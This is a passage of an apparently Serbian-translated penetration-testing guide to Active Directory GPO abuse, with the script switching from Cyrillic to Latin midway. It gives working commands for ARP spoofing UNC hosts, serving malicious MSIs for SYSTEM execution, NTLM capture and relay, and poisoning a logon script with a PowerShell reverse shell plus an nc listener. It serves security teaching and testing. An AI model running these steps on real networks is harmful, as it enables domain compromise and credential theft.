2. Направите копију `SYSVOL` само за читање и анализирајте GPO-ове тражећи **инсталацију софтвера**, **мапирања дискова** (`Drives.xml`) и **скрипте за пријављивање/покретање** које упућују на UNC путање.
3. Дајте предност смерницама које упућују на **директно име хоста** (на пример `\\DC02\share\pkg.msi`) уместо на DFS/именски простор домена, јер је лакше преусмерити путање засноване на имену хоста помоћу L2 лажирања.
4. Додајте GUID изабраног GPO-а у `gPLink` циљног OU-а да би жртва обрадила ту већ постојећу смерницу.
5. На истом домену емитовања лажирајте ARP за UNC хост и локално повежите његову IP адресу (`ip addr add <target_ip>/32 dev <iface>`) како би SMB саобраћај жртве стигао до вашег хоста.
6. Понудите очекивану путању/име датотеке са SMB сервера нападача (на пример `smbserver.py`) и сачекајте уобичајену обраду смерница.

Пример прикупљања `SYSVOL`-а и повезивања GPO-ова:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Повежите постојећи GPO са циљним OU-ом:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Отмица UNC путање за инсталацију софтвера -> SYSTEM

Ако повезани GPO инсталира MSI са UNC путање, клијент ће га преузети током **покретања рачунара** и инсталирати као **`NT AUTHORITY\SYSTEM`**. Лажирањем наведеног хоста и послуживањем злонамерног MSI-ја на **истој дељеној путањи/имену**, можете претворити `WriteGPLink` у извршавање кода као SYSTEM **без измене SYSVOL-а**.

Важна ограничења:

- **Време је важно**: нова веза се уочава при освежавању смерница (обично за око 90 минута), али се **инсталација софтвера** обично покреће при **поновном покретању**.
- Windows Installer обично прати инсталацију помоћу **`ProductCode`** пакета. Ако је производ већ инсталиран, инсталација може бити прескочена.
- Да бисте избегли одбијање инсталатера, измените злонамерни MSI тако да се његови **`ProductCode`** и **`PackageCode`** подударају са вредностима легитимног пакета који GPO очекује.
- Старе датотеке оглашавања `.aas` могу остати у `SYSVOL`, зато проверите да ли инсталација и даље изгледа активно пре него што се ослоните на њу.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Отмица UNC путање мапираног диска -> прикупљање NTLM-а / WebDAV релеј

GPP мапирања дискова у `Drives.xml` доводе до тога да се корисници аутентификују на конфигурисаној UNC путањи током пријављивања или поновног повезивања. Ako lažirate referencirani host, možete uhvatiti **NetNTLMv2**. Ako namerno izazovete neuspeh SMB-a, Windows može ponovo pokušati preko **WebDAV**-a, šaljući **NTLM preko HTTP-a**, što je mnogo pogodnije za relay napade na **LDAP(S)**, **AD CS** ili **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Otmica UNC putanje skripte za prijavu/pokretanje

Isti obrazac važi i za skripte hostovane na UNC putanji, pronađene u `SYSVOL`:

- **Skripte za prijavu** obično se izvršavaju u kontekstu **korisnika** .
- **Skripte za pokretanje** obično se izvršavaju u kontekstu **računara / SYSTEM-a** .

Ako putanja skripte upućuje na host čije ime može da se lažira, preusmerite UNC host i poslužite zamenski sadržaj skripte sa očekivane lokacije.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Trovanje skripte za prijavu u SYSVOL/NETLOGON

Putanje sa dozvolom za pisanje ispod `\\<dc>\SYSVOL\<domain>\scripts\` ili `\\<dc>\NETLOGON\` omogućavaju neovlašćenu izmenu skripti za prijavu koje se izvršavaju pri prijavi korisnika preko GPO-a. Time se ostvaruje izvršavanje koda u bezbednosnom kontekstu korisnika koji se prijavljuju.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Pronalaženje skripti za prijavu
- Pregledajte atribute korisnika da biste pronašli konfigurisanu skriptu za prijavu:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Pretražite deljene resurse domena da biste pronašli prečice ili reference ka skriptama:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Raščlanite `.lnk` datoteke da biste razrešili ciljeve koji upućuju na SYSVOL/NETLOGON (koristan DFIR trik i za napadače bez direktnog pristupa GPO-u):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound prikazuje atribut skripte za prijavu `scriptPath` objekta korisnika, ako postoji. Skripte za prijavu konfigurisane pomoću GPO-a predstavljaju zasebnu referencu pravila, pa pregledajte i odgovarajući GPO.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Provera pristupa za pisanje (ne verujte spisku deljenih resursa)
Automatizovani alati mogu prikazati SYSVOL/NETLOGON kao resurse samo za čitanje, čak i kada tačna skripta ima drugačiju NTFS ACL listu. Najpre samo za čitanje pregledajte tu datoteku i njen nadređeni direktorijum; odgovarajuće Allow ACE stavke i dalje su kandidati, jer su bitni efektivni SMB i NTFS pristup, Deny ACE stavke i trenutni token:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Ovlašćeni test pisanja treba da bude usmeren na konkretan cilj i reverzibilan, uz pravljenje rezervne kopije originalne skripte i njeno vraćanje. Nemojte prepisivati funkcionalnu skriptu za prijavu samo radi testiranja pristupa; uspešno upisivanje može dovesti do njenog izvršavanja pri sledećoj prijavi korisnika.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Trovanje VBScript skripte za prijavu radi RCE-a
Dodajte komandu koja pokreće PowerShell reverznu ljusku (generišite je na revshells.com) i sačuvajte originalnu logiku da ne biste narušili poslovnu funkcionalnost:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Osluškujte na svom hostu i sačekajte sledeću interaktivnu prijavu:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Izvršavanje se odvija pomoću tokena prijavljenog korisnika (ne SYSTEM-a). Opseg je veza GPO-a (OU, lokacija, domen) koja primenjuje tu skriptu.
- Po završetku upotrebe vratite originalni sadržaj i vremenske oznake.


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Zloupotreba ACL-ova/ACE-ova u Active Directory-ju](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Privilegovani nalozi i privilegije tokena](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Ажурирање путање напада помоћу ACL-ова](https://wald0.com/?p=112)
- [4] [Енумерација ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Ескалација привилегија помоћу ACL-ова у Active Directory-ју](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Скенирање Active Directory привилегија и привилегованих налога](https://adsecurity.org/?p=3658)
- [7] [Конструктор ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – операције над AD атрибутима/UAC-ом из Linux-а](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (чланство у групи)](https://www.samba.org/)
- [10] [HTB Puppy: злоупотреба AD ACL-ова, разбијање Argon2 хеша KeePassXC-а и дешифровање DPAPI-ја до администраторског приступа DC-у](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP около и сазнајте: отимање UNC путања GPO-а ради извршавања кода и NTLM релеја](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: експлоатација GPO-ова у Active Directory-ју путем NTLM релеја и још много тога](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU се шали? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: искоришћавање скривених вектора напада преко ACL-ова организационих јединица у Active Directory-ју](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Симулација легитимних Active Directory услуга на мрежи: случај експлоатације GPO-а](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — кретање између OU јединица и злоупотреба наслеђених ACL-ова](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [SID филтер као безбедносна граница између домена? (4. део) - напад преко GPO-а на локацији](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Невидљива локација: пописивање и напади на Active Directory локације](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [Задња врата за смернице групе](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Опсег смерница групе у систему Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
